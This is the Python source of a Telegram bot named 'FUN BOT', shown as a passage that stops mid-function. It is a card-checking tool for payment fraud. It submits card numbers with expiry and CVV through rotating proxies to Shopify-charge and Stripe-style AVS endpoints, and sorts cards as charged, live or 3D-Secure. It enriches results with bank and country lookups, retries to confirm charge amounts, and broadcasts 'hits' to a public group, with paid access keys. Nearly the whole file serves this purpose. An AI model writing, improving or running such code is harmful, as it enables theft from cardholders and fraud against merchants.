# main.py — FUN BOT (v13, AVS + feedback + public GC + broadcast)
# Render ready. Python 3.12 (`.python-version` = 3.12.7)
# requirements.txt:
#   aiogram==3.13.1
#   aiohttp==3.10.10
#   aiohttp-socks>=0.8.0

import asyncio
import aiohttp
import json
import os
import random
import re
import string
import time
import logging
from datetime import datetime
from pathlib import Path

from aiogram import Bot, Dispatcher, Router, F
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile,
)
from aiogram.filters import Command
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiohttp import web

try:
    from aiohttp_socks import ProxyConnector
    SOCKS_AVAILABLE = True
except ImportError:
    ProxyConnector = None
    SOCKS_AVAILABLE = False

# ═══════════════════════════════════════════════════════════════
# CONFIG
# ═══════════════════════════════════════════════════════════════
logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("funbot")

BOT_TOKEN       = os.environ.get("BOT_TOKEN", "").strip()
ADMIN_ID        = int(os.environ.get("ADMIN_ID", "8919487892"))
PORT            = int(os.environ.get("PORT", "8080"))
API_TIMEOUT     = int(os.environ.get("API_TIMEOUT", "40"))
AVS_TIMEOUT     = int(os.environ.get("AVS_TIMEOUT", "40"))

CONCURRENCY        = int(os.environ.get("CONCURRENCY", "150"))
RETRY_CONCURRENCY  = int(os.environ.get("RETRY_CONCURRENCY", "100"))
API_CONCURRENT     = int(os.environ.get("API_CONCURRENT", "50"))
AVS_CONCURRENCY    = int(os.environ.get("AVS_CONCURRENCY", "80"))

MAX_ERROR_ATTEMPTS   = int(os.environ.get("MAX_ERROR_ATTEMPTS", "5"))
MAX_PRICE_ATTEMPTS   = int(os.environ.get("MAX_PRICE_ATTEMPTS", "4"))
MAX_DECLINE_ATTEMPTS = int(os.environ.get("MAX_DECLINE_ATTEMPTS", "3"))
MAX_AVS_ATTEMPTS     = int(os.environ.get("MAX_AVS_ATTEMPTS", "3"))

MAX_ROUNDS        = int(os.environ.get("MAX_ROUNDS", "8"))
RETRY_DELAY       = float(os.environ.get("RETRY_DELAY", "0.2"))
MAX_SESSION_SEC   = int(os.environ.get("MAX_SESSION_SEC", "1800"))
BAD_API_ERROR_RATE = float(os.environ.get("BAD_API_ERROR_RATE", "0.95"))

PROXY_TIMEOUT   = float(os.environ.get("PROXY_TIMEOUT", "10"))
PROXY_HQ_MS     = float(os.environ.get("PROXY_HQ_MS", "6.0"))
PROXY_CONSEC_ERROR_LIMIT = int(os.environ.get("PROXY_CONSEC_ERROR_LIMIT", "8"))

BIN_LOOKUP_TIMEOUT = float(os.environ.get("BIN_LOOKUP_TIMEOUT", "3.0"))
BIN_COOLDOWN       = float(os.environ.get("BIN_COOLDOWN", "60.0"))

BC_RATE_LIMIT      = float(os.environ.get("BC_RATE_LIMIT", "0.05"))  # 20/sec safe

DATA_DIR = Path("data"); DATA_DIR.mkdir(exist_ok=True)
STATE_FILE = DATA_DIR / "state.json"
BIN_CACHE_FILE = DATA_DIR / "bin_cache.json"

# ═══════════════════════════════════════════════════════════════
# STATE
# ═══════════════════════════════════════════════════════════════
DEFAULT_STATE = {
    "keys": {},
    "apis": [],
    "avs_apis": [],       # NEW: separate AVS APIs
    "proxies": [],
    "alive_proxies": [],
    "welcome_image": None,
    "admin_gc": None,
    "public_gc": None,    # NEW: public GC for hit logs & feedback
    "users": {},
    "proxy_stats": {},
    "user_stats": {},
    "feedback_pending": [],   # NEW: [{id, uid, username, text, image, ts}]
    "feedback_counter": 0,
    "avs_user_stats": {},     # NEW: per-user AVS stats
}

def load_state():
    if STATE_FILE.exists():
        try:
            s = json.loads(STATE_FILE.read_text())
            for k, v in DEFAULT_STATE.items(): s.setdefault(k, v)
            return s
        except Exception: log.exception("state load failed")
    return json.loads(json.dumps(DEFAULT_STATE))

def save_state():
    try: STATE_FILE.write_text(json.dumps(STATE, indent=2))
    except Exception: log.exception("state save failed")

STATE = load_state()
SESSIONS = {}
AVS_SESSIONS = {}     # NEW: per-user AVS sessions
API_STATS = {}
API_SEMS = {}
LAST_SESSIONS = {}

def load_bin_cache():
    if BIN_CACHE_FILE.exists():
        try: return json.loads(BIN_CACHE_FILE.read_text())
        except Exception: pass
    return {}

def save_bin_cache():
    try: BIN_CACHE_FILE.write_text(json.dumps(BIN_CACHE, indent=2))
    except Exception: pass

BIN_CACHE = load_bin_cache()
BIN_LAST_429 = 0.0

# ═══════════════════════════════════════════════════════════════
# HELPERS
# ═══════════════════════════════════════════════════════════════
CARD_RE = re.compile(r"^(\d{15,16})\|(\d{1,2})\|(\d{2,4})\|(\d{3,4})$")

def is_admin(uid: int) -> bool: return uid == ADMIN_ID
def has_access(uid: int) -> bool:
    if is_admin(uid): return True
    return bool(STATE["users"].get(str(uid), {}).get("access"))

def gen_key() -> str:
    return "FUN-BOT-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=8))

def gen_session_id() -> str:
    return "".join(random.choices(string.ascii_uppercase + string.digits, k=8))

def normalize_card(line: str) -> str | None:
    line = line.strip().replace(" ", "")
    m = CARD_RE.match(line)
    if not m: return None
    cc, mm, yy, cvv = m.groups()
    if len(mm) == 1: mm = "0" + mm
    if len(yy) == 4: yy = yy[-2:]
    return f"{cc}|{mm}|{yy}|{cvv}"

def card_hash_index(card: str, n: int) -> int:
    if n <= 0: return 0
    return abs(hash(card)) % n

# NEW — fancy small caps formatting for public GC logs
FANCY_MAP = {
    'a': 'ᴀ', 'b': 'ʙ', 'c': 'ᴄ', 'd': 'ᴅ', 'e': 'ᴇ', 'f': 'ꜰ', 'g': 'ɢ', 'h': 'ʜ',
    'i': 'ɪ', 'j': 'ᴊ', 'k': 'ᴋ', 'l': 'ʟ', 'm': 'ᴍ', 'n': 'ɴ', 'o': 'ᴏ', 'p': 'ᴘ',
    'q': 'ǫ', 'r': 'ʀ', 's': 'ꜱ', 't': 'ᴛ', 'u': 'ᴜ', 'v': 'ᴠ', 'w': 'ᴡ', 'x': 'x',
    'y': 'ʏ', 'z': 'ᴢ',
    'A': 'A', 'B': 'B', 'C': 'C', 'D': 'D', 'E': 'E', 'F': 'F', 'G': 'G', 'H': 'H',
    'I': 'I', 'J': 'J', 'K': 'K', 'L': 'L', 'M': 'M', 'N': 'N', 'O': 'O', 'P': 'P',
    'Q': 'Q', 'R': 'R', 'S': 'S', 'T': 'T', 'U': 'U', 'V': 'V', 'W': 'W', 'X': 'X',
    'Y': 'Y', 'Z': 'Z',
}

def fancy(text: str) -> str:
    return ''.join(FANCY_MAP.get(c, c) for c in str(text))

def fancy_header(text: str) -> str:
    """[  ꜰᴜɴ ʙᴏᴛ  ] style header with spacing."""
    return f"[  {fancy(text)}  ]"

# ═══════════════════════════════════════════════════════════════
# PRICE PARSING
# ═══════════════════════════════════════════════════════════════
PRICE_RE = re.compile(r'^\s*(\?|[\d.,]+)\s*([A-Z]{3})?\s*$', re.I)

def extract_price_currency(price_raw, currency_raw):
    p = str(price_raw or "").strip()
    c = str(currency_raw or "").strip().upper()
    if not p or p.lower() in ("none", "null", "n/a"): return "?", c
    m = PRICE_RE.match(p)
    if m:
        val, cur = m.groups()
        if cur and not c: c = cur.upper()
        if val == "?": return "?", c
        if re.search(r'\d', val): return val.strip(".,"), c
        return "?", c
    digit_match = re.search(r'[\d.,]+', p)
    if digit_match and re.search(r'\d', digit_match.group(0)):
        cur_match = re.search(r'[A-Z]{3}', p.upper())
        if cur_match and not c: c = cur_match.group(0)
        return digit_match.group(0).strip(".,"), c
    return "?", c

def price_is_resolved(price_val: str) -> bool:
    if not price_val: return False
    p = str(price_val).strip()
    if p in ("?", "", "None", "null", "n/a", "N/A"): return False
    if not re.search(r'\d', p): return False
    try:
        if float(p.replace(",", "")) == 0.0: return False
    except (ValueError, TypeError): return False
    return True

# ═══════════════════════════════════════════════════════════════
# PROXY
# ═══════════════════════════════════════════════════════════════
PROXY_CHECK_URLS = [
    "https://api.ipify.org?format=json",
    "https://httpbin.org/ip",
    "https://ifconfig.me/all.json",
]

def parse_proxy(raw: str):
    raw = raw.strip()
    if not raw: return None, False
    scheme = "http"
    if "://" in raw: scheme, raw = raw.split("://", 1)
    is_socks = scheme in ("socks4", "socks5", "socks5h")
    if "@" in raw: return f"{scheme}://{raw}", is_socks
    parts = raw.split(":")
    if len(parts) == 2: return f"{scheme}://{parts[0]}:{parts[1]}", is_socks
    if len(parts) == 4: return f"{scheme}://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}", is_socks
    return None, False

def proxy_url(raw: str) -> str | None:
    u, _ = parse_proxy(raw); return u

def proxy_display(raw: str) -> str:
    raw = raw.strip()
    if "://" in raw: raw = raw.split("://", 1)[1]
    if "@" in raw: raw = raw.rsplit("@", 1)[1]
    return raw.split(":")[0]

async def check_egress() -> bool:
    async with aiohttp.ClientSession() as s:
        for url in PROXY_CHECK_URLS:
            try:
                async with s.get(url, timeout=aiohttp.ClientTimeout(total=10)) as r:
                    if r.status == 200: return True
            except Exception: continue
    return False

async def validate_proxy(raw: str) -> dict | None:
    pu, is_socks = parse_proxy(raw)
    if not pu: return None
    if is_socks and not SOCKS_AVAILABLE: return None
    for _ in range(2):
        t0 = time.time(); ok = False
        for url in PROXY_CHECK_URLS:
            try:
                if is_socks:
                    connector = ProxyConnector.from_url(pu)
                    async with aiohttp.ClientSession(connector=connector) as s:
                        async with s.get(url, timeout=aiohttp.ClientTimeout(total=PROXY_TIMEOUT)) as r:
                            if r.status == 200 and time.time() - t0 <= PROXY_HQ_MS: ok = True; break
                else:
                    async with aiohttp.ClientSession() as s:
                        async with s.get(url, proxy=pu, timeout=aiohttp.ClientTimeout(total=PROXY_TIMEOUT)) as r:
                            if r.status == 200 and time.time() - t0 <= PROXY_HQ_MS: ok = True; break
            except Exception: continue
        if not ok: return None
    return {"proxy": raw, "time": round(time.time() - t0, 2)}

async def check_proxies_batch(raw_list: list[str]) -> dict:
    alive, dead, bad_format = [], [], []
    sem = asyncio.Semaphore(30)
    async def one(p):
        async with sem:
            if not proxy_url(p): bad_format.append(p); return
            r = await validate_proxy(p)
            if r: alive.append(p)
            else: dead.append(p)
    await asyncio.gather(*[one(p) for p in raw_list], return_exceptions=True)
    return {"alive": alive, "dead": dead, "bad_format": bad_format}

# ═══════════════════════════════════════════════════════════════
# PROXY QUALITY
# ═══════════════════════════════════════════════════════════════
def update_proxy_stat(proxy: str, result: dict):
    if not proxy: return
    stats = STATE["proxy_stats"].setdefault(proxy, {
        "total": 0, "unknown": 0, "error": 0, "good": 0, "hits": 0, "consec_error": 0,
    })
    stats["total"] += 1
    cat = result.get("category")
    is_err = result.get("error") or cat == "ERROR"
    if is_err:
        stats["error"] += 1
        stats["consec_error"] = stats.get("consec_error", 0) + 1
    elif cat in ("CHARGED", "LIVE", "3D") and price_is_resolved(result.get("price")):
        stats["hits"] = stats.get("hits", 0) + 1
        stats["good"] += 1; stats["consec_error"] = 0
    elif price_is_resolved(result.get("price")):
        stats["good"] += 1; stats["consec_error"] = 0
    else:
        stats["unknown"] += 1; stats["consec_error"] = 0

def pick_proxy(proxy_list: list[str], exclude: str | None = None) -> str | None:
    if not proxy_list: return None
    if len(proxy_list) == 1: return proxy_list[0]
    candidates = [p for p in proxy_list if p != exclude] if exclude else list(proxy_list)
    if not candidates: candidates = list(proxy_list)
    weights = []
    for p in candidates:
        stats = STATE["proxy_stats"].get(p, {})
        total = stats.get("total", 0)
        if total < 3: weights.append(1.0); continue
        hits = stats.get("hits", 0); good = stats.get("good", 0); errors = stats.get("error", 0)
        w = 0.3 + (hits / total) * 5.0 + (good / total) * 1.5 - (errors / total) * 1.2
        weights.append(max(0.05, w))
    try: return random.choices(candidates, weights=weights, k=1)[0]
    except Exception: return random.choice(candidates)

def proxy_is_dead(proxy: str) -> str | None:
    stats = STATE["proxy_stats"].get(proxy)
    if not stats: return None
    if stats.get("consec_error", 0) >= PROXY_CONSEC_ERROR_LIMIT:
        return f"{stats['consec_error']} consecutive errors"
    return None

def purge_dead_proxies() -> list[tuple[str, str]]:
    alive = STATE.get("alive_proxies", []); removed = []
    for p in list(alive):
        reason = proxy_is_dead(p)
        if reason:
            alive.remove(p); removed.append((p, reason))
            log.info(f"PURGED dead proxy {proxy_display(p)} — {reason}")
    if removed: save_state()
    return removed

# ═══════════════════════════════════════════════════════════════
# BIN LOOKUP
# ═══════════════════════════════════════════════════════════════
async def lookup_bin(bin_num: str) -> dict:
    global BIN_LAST_429
    fallback = {"bank": "N/A", "brand": "N/A", "country": "N/A"}
    bin_num = (bin_num or "").strip()[:8]
    if len(bin_num) < 6: return fallback
    if bin_num in BIN_CACHE:
        c = BIN_CACHE[bin_num]
        return {"bank": c.get("bank", "N/A"), "brand": c.get("brand", "N/A"), "country": c.get("country", "N/A")}
    if time.time() - BIN_LAST_429 < BIN_COOLDOWN: return fallback
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(f"https://lookup.binlist.net/{bin_num}",
                             headers={"Accept-Version": "3"},
                             timeout=aiohttp.ClientTimeout(total=BIN_LOOKUP_TIMEOUT)) as r:
                if r.status == 200:
                    data = await r.json(content_type=None)
                    info = {
                        "bank": (data.get("bank") or {}).get("name") or "N/A",
                        "brand": data.get("scheme") or data.get("brand") or "N/A",
                        "country": (data.get("country") or {}).get("name") or "N/A",
                    }
                    BIN_CACHE[bin_num] = info; save_bin_cache(); return info
                elif r.status == 429: BIN_LAST_429 = time.time(); return fallback
                elif r.status == 404:
                    BIN_CACHE[bin_num] = fallback; save_bin_cache(); return fallback
                return fallback
    except (asyncio.TimeoutError, Exception): return fallback

async def enrich_with_bin(r: dict) -> dict:
    bin_num = r.get("bin") or r["card"][:6]
    if not bin_num or len(bin_num) < 6: return r
    needs = (not r.get("bank") or r["bank"] == "N/A"
             or not r.get("brand") or r["brand"] == "N/A"
             or not r.get("country") or r["country"] == "N/A")
    if not needs: return r
    info = await lookup_bin(bin_num)
    if info["bank"] != "N/A": r["bank"] = info["bank"]
    if info["brand"] != "N/A": r["brand"] = info["brand"]
    if info["country"] != "N/A": r["country"] = info["country"]
    return r

# ═══════════════════════════════════════════════════════════════
# API RESPONSE PARSING (shared)
# ═══════════════════════════════════════════════════════════════
RESPONSE_KEYWORDS = {
    "ORDER_PLACED": "CHARGED", "ORDER_CONFIRMED": "CHARGED",
    "ORDER_SUCCESS": "CHARGED", "CHARGE_SUCCESS": "CHARGED",
    "INSUFFICIENT_FUNDS": "LIVE", "INSUFFICIENTFUNDS": "LIVE", "INSUFFICIENT": "LIVE",
    "OTP_REQUIRED": "3D", "3DS_REQUIRED": "3D", "3D_SECURE": "3D",
    "3DSECURE": "3D", "AUTHENTICATION_REQUIRED": "3D",
    "CARD_DECLINED": "DECLINED", "GENERIC_DECLINE": "DECLINED",
    "DO_NOT_HONOR": "DECLINED", "DECLINED": "DECLINED",
    "INVALID_CARD": "DECLINED", "EXPIRED_CARD": "DECLINED",
}

def scan_response_keyword(text: str) -> tuple[str, str]:
    up = (text or "").upper()
    for kw in sorted(RESPONSE_KEYWORDS.keys(), key=len, reverse=True):
        if kw in up: return kw, RESPONSE_KEYWORDS[kw]
    return "", ""

def find_ci_value(obj, keys: set, default=None):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k.lower() in keys and v not in (None, "", "None", "null"): return v
        for v in obj.values():
            if isinstance(v, (dict, list)):
                r = find_ci_value(v, keys, None)
                if r is not None: return r
    elif isinstance(obj, list):
        for item in obj:
            r = find_ci_value(item, keys, None)
            if r is not None: return r
    return default

def parse_response(data, card: str, proxy: str, elapsed: float) -> dict:
    base = {
        "card": card, "response": "", "price": "?", "currency": "",
        "gateway": "Shopify Payments", "bin": card[:6], "bank": "N/A",
        "brand": "N/A", "country": "N/A", "proxy": proxy,
        "time": round(elapsed, 2), "category": "ERROR", "error": True, "raw_debug": "",
    }
    if data is None: return base
    try: raw = json.dumps(data, ensure_ascii=False)
    except Exception: raw = str(data)
    base["raw_debug"] = raw[:300]

    resp_str, category = scan_response_keyword(raw)
    if not resp_str:
        v = find_ci_value(data, {"response", "result", "message", "msg", "res",
                                 "reason", "detail", "outcome", "state", "status"})
        if v and isinstance(v, (str, int)):
            resp_str = str(v)
            _, category = scan_response_keyword(resp_str)
            if not category: category = "DECLINED"

    err_v = find_ci_value(data, {"error", "err", "errors", "error_message", "error_msg"})
    if err_v and not resp_str:
        base["response"] = f"API_ERR: {str(err_v)[:80]}"
        base["category"] = "ERROR"; return base
    if not resp_str: return base

    price_v = find_ci_value(data, {"price", "amount", "amt", "cost", "value"})
    currency_v = find_ci_value(data, {"currency", "curr", "cur"})
    price, currency = extract_price_currency(price_v, currency_v)

    gateway = str(find_ci_value(
        data, {"gateway", "gate", "gtw", "gateway_name", "shop",
               "merchant", "site", "processor"}) or "Shopify Payments")
    bin_num  = str(find_ci_value(data, {"bin", "card_bin", "bin_number"}) or card[:6])
    bank     = str(find_ci_value(data, {"bank", "bank_name", "issuer"}) or "N/A")
    brand    = str(find_ci_value(data, {"brand", "card_brand", "level", "card_level", "scheme", "card_type"}) or "N/A")
    country  = str(find_ci_value(data, {"country", "card_country", "country_code", "iso"}) or "N/A")

    return {
        "card": card, "response": resp_str, "price": price, "currency": currency,
        "gateway": gateway, "bin": bin_num, "bank": bank, "brand": brand,
        "country": country, "proxy": proxy, "time": round(elapsed, 2),
        "category": category or "DECLINED", "error": False, "raw_debug": raw[:300],
    }

# ═══════════════════════════════════════════════════════════════
# API CALL (card checker)
# ═══════════════════════════════════════════════════════════════
def get_api_sem(endpoint: str) -> asyncio.Semaphore:
    if endpoint not in API_SEMS: API_SEMS[endpoint] = asyncio.Semaphore(API_CONCURRENT)
    return API_SEMS[endpoint]

def record_api_stat(endpoint: str, success: bool, rate_limited: bool = False):
    stats = API_STATS.setdefault(endpoint, {"calls": 0, "errors": 0, "429": 0})
    stats["calls"] += 1
    if not success: stats["errors"] += 1
    if rate_limited: stats["429"] += 1

def select_api_order(card: str, attempt: int, apis: list[str]) -> list[str]:
    scored = []; now = time.time()
    for i, ep in enumerate(apis):
        st = API_STATS.get(ep, {})
        calls = max(1, st.get("calls", 0))
        score = 1.0 - st.get("errors", 0) / calls
        if now < st.get("cooldown_until", 0): score = -100
        scored.append((score, i, ep))
    scored.sort(reverse=True)
    n = len(scored)
    if n == 0: return []
    start = (card_hash_index(card, n) + (attempt - 1)) % n
    return [scored[(start + j) % n][2] for j in range(n)]

async def call_api(http, card: str, proxy: str, attempt_number: int = 1, session=None):
    parts = card.split("|")
    if len(parts) != 4:
        return {"card": card, "response": "BAD_CARD", "price": "?", "currency": "",
                "gateway": "", "bin": "", "bank": "N/A", "brand": "N/A", "country": "N/A",
                "proxy": proxy, "time": 0, "category": "ERROR", "error": True, "raw_debug": ""}
    apis = list(STATE["apis"])
    if not apis:
        return {"card": card, "response": "NO_API", "price": "?", "currency": "",
                "gateway": "", "bin": card[:6], "bank": "N/A", "brand": "N/A", "country": "N/A",
                "proxy": proxy, "time": 0, "category": "ERROR", "error": True, "raw_debug": ""}
    ordered = select_api_order(card, attempt_number, apis)
    cc, mm, yy, cvv = parts
    t0 = time.time()
    for endpoint in ordered:
        if session and session.get("cancel"): return None
        st = API_STATS.get(endpoint)
        if st and time.time() < st.get("cooldown_until", 0): continue
        try:
            async with get_api_sem(endpoint):
                base = endpoint.rstrip("/")
                url = f"{base}/?{cc}|{mm}|{yy}|{cvv}&proxy={proxy}"
                try:
                    async with http.get(url, timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                        if r.status == 200:
                            record_api_stat(endpoint, True)
                            try: data = await r.json(content_type=None)
                            except Exception:
                                txt = await r.text()
                                resp_str, cat = scan_response_keyword(txt)
                                if resp_str:
                                    return {"card": card, "response": resp_str, "price": "?",
                                            "currency": "", "gateway": "Shopify Payments",
                                            "bin": card[:6], "bank": "N/A", "brand": "N/A", "country": "N/A",
                                            "proxy": proxy, "time": round(time.time() - t0, 2),
                                            "category": cat, "error": False, "raw_debug": txt[:300]}
                                continue
                            return parse_response(data, card, proxy, time.time() - t0)
                        elif r.status == 429:
                            record_api_stat(endpoint, False, rate_limited=True)
                            API_STATS[endpoint] = API_STATS.get(endpoint, {})
                            API_STATS[endpoint]["cooldown_until"] = time.time() + 20
                            continue
                        else:
                            record_api_stat(endpoint, False); continue
                except asyncio.TimeoutError:
                    record_api_stat(endpoint, False); continue
                except Exception:
                    record_api_stat(endpoint, False); continue
        except Exception: continue
    return {"card": card, "response": "API_ERROR", "price": "?", "currency": "",
            "gateway": "", "bin": card[:6], "bank": "N/A", "brand": "N/A", "country": "N/A",
            "proxy": proxy, "time": round(time.time() - t0, 2),
            "category": "ERROR", "error": True, "raw_debug": ""}

# ═══════════════════════════════════════════════════════════════
# NEW: AVS API CALL & CLASSIFICATION
# ═══════════════════════════════════════════════════════════════
def classify_avs(data) -> dict:
    """Extract AVS + CVV codes and classify result. Flexible key matching."""
    avs_raw = find_ci_value(data, {"avs", "avs_code", "avs_result", "avs_response",
                                    "avsresponse", "avs_response_code"})
    cvv_raw = find_ci_value(data, {"cvv", "cvv_code", "cvv_result", "cvv_response",
                                    "cvvresponse", "cvv_response_code", "cvc_code"})
    resp_raw = find_ci_value(data, {"response", "status", "result", "message",
                                     "msg", "detail", "reason"})
    gateway = find_ci_value(data, {"gateway", "gate", "processor", "gateway_name"})
    raw_msg = find_ci_value(data, {"message", "msg", "raw", "description", "detail"})

    avs = str(avs_raw or "U").strip().upper()[:2] or "U"
    cvv = str(cvv_raw or "U").strip().upper()[:2] or "U"
    resp = str(resp_raw or "").strip()
    gateway = str(gateway or "Stripe Auth")
    message = str(raw_msg or resp or "").strip()

    # Category logic
    # AVS codes: Y=full match, A=addr only, Z=zip only, N=no match, M=partial, U/S/R=unknown/unsupported
    # CVV codes: M=match, N=no match, P=not processed, U=unchecked, S=not on file
    if avs == "Y" and cvv == "M":
        category = "HIT"
        label = "AVS + CVV MATCH"
    elif avs == "Y":
        category = "HIT"
        label = "AVS FULL MATCH"
    elif cvv == "M" and avs in ("A", "Z", "M"):
        category = "PARTIAL"
        label = "CVV MATCH · AVS PARTIAL"
    elif avs in ("A", "Z", "M") or cvv == "M":
        category = "PARTIAL"
        label = "PARTIAL MATCH"
    elif avs == "N" and cvv == "N":
        category = "MISS"
        label = "NO MATCH"
    elif avs == "N":
        category = "MISS"
        label = "AVS FAILED"
    elif cvv == "N":
        category = "MISS"
        label = "CVV FAILED"
    elif resp.upper() in ("APPROVED", "SUCCESS", "AUTHORIZED", "PAYMENT_METHOD_ADDED"):
        category = "APPROVED"
        label = "APPROVED"
    elif resp.upper() in ("DECLINED", "FAILED", "REJECTED", "ERROR"):
        category = "MISS"
        label = "DECLINED"
    else:
        category = "UNKNOWN"
        label = "UNKNOWN"

    return {
        "avs": avs,
        "cvv": cvv,
        "response": resp,
        "message": message,
        "gateway": gateway,
        "category": category,
        "label": label,
    }

async def call_avs_api(http, card: str, proxy: str) -> dict:
    parts = card.split("|")
    if len(parts) != 4:
        return {"card": card, "category": "ERROR", "avs": "U", "cvv": "U",
                "response": "BAD_CARD", "message": "", "gateway": "Stripe Auth",
                "proxy": proxy, "time": 0, "error": True}
    apis = list(STATE.get("avs_apis", []))
    if not apis:
        return {"card": card, "category": "ERROR", "avs": "U", "cvv": "U",
                "response": "NO_AVS_API", "message": "", "gateway": "Stripe Auth",
                "proxy": proxy, "time": 0, "error": True}

    cc, mm, yy, cvv = parts
    t0 = time.time()
    random.shuffle(apis)
    for endpoint in apis:
        base = endpoint.rstrip("/")
        url = f"{base}/?{cc}|{mm}|{yy}|{cvv}&proxy={proxy}"
        try:
            async with http.get(url, timeout=aiohttp.ClientTimeout(total=AVS_TIMEOUT)) as r:
                if r.status == 200:
                    try: data = await r.json(content_type=None)
                    except Exception:
                        txt = await r.text()
                        data = {"response": txt[:200]}
                    res = classify_avs(data)
                    res.update({
                        "card": card, "proxy": proxy,
                        "time": round(time.time() - t0, 2),
                        "error": res["category"] == "ERROR",
                    })
                    return res
        except asyncio.TimeoutError:
            continue
        except Exception:
            continue
    return {"card": card, "category": "ERROR", "avs": "U", "cvv": "U",
            "response": "API_ERROR", "message": "", "gateway": "Stripe Auth",
            "proxy": proxy, "time": round(time.time() - t0, 2), "error": True}

def avs_needs_retry(res: dict | None, attempts: int) -> bool:
    if not res: return True
    if res.get("error") or res.get("category") == "ERROR":
        return attempts < MAX_AVS_ATTEMPTS
    if res.get("category") == "UNKNOWN":
        return attempts < MAX_AVS_ATTEMPTS
    return False

# ═══════════════════════════════════════════════════════════════
# RETRY BUDGET (card checker)
# ═══════════════════════════════════════════════════════════════
def needs_retry(res: dict | None, attempts: int) -> bool:
    if not res: return True
    cat = res.get("category")
    is_err = res.get("error") or cat == "ERROR"
    if is_err: return attempts < MAX_ERROR_ATTEMPTS
    if cat in ("CHARGED", "LIVE", "3D"):
        if price_is_resolved(res.get("price")): return False
        return attempts < MAX_PRICE_ATTEMPTS
    if price_is_resolved(res.get("price")): return False
    return attempts < MAX_DECLINE_ATTEMPTS

def is_final(res: dict | None, attempts: int) -> bool:
    return not needs_retry(res, attempts)

# ═══════════════════════════════════════════════════════════════
# PUBLIC GC LOGGING (new)
# ═══════════════════════════════════════════════════════════════
async def send_public_gc_hit(bot: Bot, r: dict):
    """Format a CHARGED or LIVE hit in fancy style and send to public_gc."""
    gc = STATE.get("public_gc")
    if not gc: return

    cat = r.get("category")
    if cat == "CHARGED":
        status_line = f"{fancy('ORDER PLACED')} ✅"
        raw_line = f"{fancy('Hit Detected')} 💎"
    elif cat == "LIVE":
        status_line = f"{fancy('INSUFFICIENT FUNDS')} ✅"
        raw_line = f"{fancy('Live Card')} ✨"
    elif cat == "3D":
        status_line = f"{fancy('OTP REQUIRED')} 🔐"
        raw_line = f"{fancy('3D Secure')} 🔐"
    else:
        return

    price = r.get("price", "?")
    currency = r.get("currency", "")
    amount_str = f"${price} {currency}".strip() if price_is_resolved(price) else "N/A"

    gateway = r.get("gateway") or "Shopify Payments"
    bank = r.get("bank") or "N/A"
    brand = r.get("brand") or "N/A"
    country = r.get("country") or "N/A"

    text = (
        f"{fancy_header('FUN BOT')} ➺ {status_line}\n"
        f"{fancy('Gate')} ➺ {fancy(gateway)}\n"
        f"{fancy('Amount')} ➺ {amount_str}\n"
        f"{fancy('Raw')} ➺ {raw_line}\n"
        f"{fancy('Bank')} ➺ {fancy(bank)}\n"
        f"{fancy('Country')} ➺ {fancy(country)}\n"
        f"{fancy('User')} ➺ Hidden 💎"
    )
    try:
        await bot.send_message(int(gc), text, parse_mode=ParseMode.HTML)
    except Exception:
        log.exception("public GC send failed")

# ═══════════════════════════════════════════════════════════════
# UI
# ═══════════════════════════════════════════════════════════════
def welcome_text() -> str:
    return (
        "FUN BOT\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "blazing speeds · smart retries · accuracy\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "Dev → Not found"
    )

def welcome_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Profile", callback_data="menu_profile"),
         InlineKeyboardButton(text="Stats", callback_data="menu_stats"),
         InlineKeyboardButton(text="Commands", callback_data="menu_commands")],
        [InlineKeyboardButton(text="Pricing", callback_data="menu_pricing")],
        [InlineKeyboardButton(text="Dev", callback_data="menu_dev"),
         InlineKeyboardButton(text="Support", callback_data="menu_support")],
        [InlineKeyboardButton(text="Admin Panel", callback_data="admin_panel")],
        [InlineKeyboardButton(text="Close", callback_data="close")],
    ])

def _count_final(session: dict) -> dict:
    results = session.get("results", {})
    attempts_map = session.get("attempt_map", {})
    final_results = [r for c, r in results.items() if is_final(r, attempts_map.get(c, 1))]
    return {
        "resolved": len(final_results),
        "charged":  sum(1 for r in final_results if r.get("category") == "CHARGED"),
        "live":     sum(1 for r in final_results if r.get("category") == "LIVE"),
        "3d":       sum(1 for r in final_results if r.get("category") == "3D"),
        "declined": sum(1 for r in final_results if r.get("category") == "DECLINED"),
        "error":    sum(1 for r in final_results if r.get("category") == "ERROR"),
    }

def status_text(session: dict, status: str = "Processing") -> str:
    total = len(session.get("cards", []))
    c = _count_final(session); resolved = c["resolved"]
    pct = int(resolved / total * 100) if total else 0
    elapsed = int(time.time() - session.get("start", time.time()))
    m_min, s_sec = divmod(elapsed, 60)
    filled = int(resolved / total * 20) if total else 0
    filled = max(0, min(20, filled))
    bar = "━" * filled + "░" * (20 - filled)

    eta = ""
    if status == "Processing" and resolved > 0 and elapsed > 0 and resolved < total:
        rate = resolved / elapsed
        if rate > 0:
            eta_sec = int((total - resolved) / rate)
            em, es = divmod(eta_sec, 60)
            eta = f" · ETA {em}m {es}s" if eta_sec >= 60 else f" · ETA {eta_sec}s"

    if status == "Processing": header = f"⚙ Processing · {pct}%"
    elif status == "Stopped": header = f"⚠ Stopped · {pct}%"
    else: header = f"✓ Completed · {pct}%"

    cat_line = f"💎 {c['charged']}  ✅ {c['live']}  ⛨ {c['3d']}  ❌ {c['declined']}"
    if c["error"] > 0: cat_line += f"  ⚠️ {c['error']}"

    return f"{header}\n{bar}\nResolved {resolved} / {total}\n{cat_line}\n{m_min}m {s_sec}s{eta}"

def status_kb(session: dict) -> InlineKeyboardMarkup:
    c = _count_final(session)
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=f"All ({c['resolved']})", callback_data="sess_all")],
        [InlineKeyboardButton(text=f"Charged ({c['charged']})", callback_data="sess_charged"),
         InlineKeyboardButton(text=f"Approved ({c['charged'] + c['live']})", callback_data="sess_approved")],
        [InlineKeyboardButton(text="Stop", callback_data="sess_stop")],
    ])

def card_status_text(r: dict) -> str:
